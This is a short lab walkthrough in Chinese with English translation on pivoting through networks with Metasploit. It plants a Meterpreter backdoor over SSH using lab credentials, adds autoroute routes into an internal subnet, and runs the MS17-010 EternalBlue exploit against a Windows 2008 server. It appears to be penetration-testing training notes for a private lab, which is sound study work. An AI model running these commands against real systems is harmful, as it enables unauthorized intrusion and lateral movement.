Meterpreter
===
🔙 [MENU README](./Pivot%20&%20Double%20Pivot.md)


# Enviroment
Parrot 
```bash
# eth0 : 192.168.0.18
# eth1 : 172.19.19.18
```
SSH
```bash
# eth0 : 192.168.0.70
# eth1 : 172.19.19.70
sudo ifconfig eth0 down
```
Windows 2008 (Web Server)
```bash
# eth0 : 192.168.0.7
# eth1 : 172.19.19.7
Disable 172.19.19.7
```

# MSF
![](./MSF.png)
```
做法: practice:
1. SSH過去SSH Server種Meterpreter後門後會彈一個Reverse Connection回來
After SSHing into the SSH server and creating a Meterpreter backdoor, a "Reverse Connection" message will pop up.
2. Session建立後做Session Routing Session Routing is performed after the Session is established.
```
```
MSF的autoroute模組是MSF框架中自帶的路由轉送功能 MSF's autoroute module is a built-in routing function within the MSF framework.
實作是MSF框架在已經取得的Meterpreter Shell的基礎上 The implementation is based on the MSF framework and the already established Meterpreter Shell.
增加一條去往「內網」的路由，直接使用MSF去存取原本不能 Add a route to the "internal network" and use MSF directly to access resources that were previously inaccessible.
直接存取的內部網路資源，只要路由可達我們即可使用MSF來 We can use MSF to access internal network resources directly, as long as the route is reachable.
進行探測 Conduct detection
```
SSH
```bash
msfconsole -q
# msf
use exploit/multi/ssh/sshexec
set lhost 192.168.0.18
set rhosts 172.19.19.70
set username administrator
set password Infinit3
exploit
# meterpreter
shell
```
**Session-Routing**
```bash
run get_local_subnets
run post/multi/manage/autoroute OPTION=s
run autoroute -p  #gateway : Session1
background


#也可以使用route add去設置 #You can also use `route add` to set it.
```
MS17_010
```bash
search ms17_010
use exploit/windows/smb/ms17_010_eternalblue
show options
set rhosts 192.168.0.7
set lhost  172.19.19.18
check
exploit
```

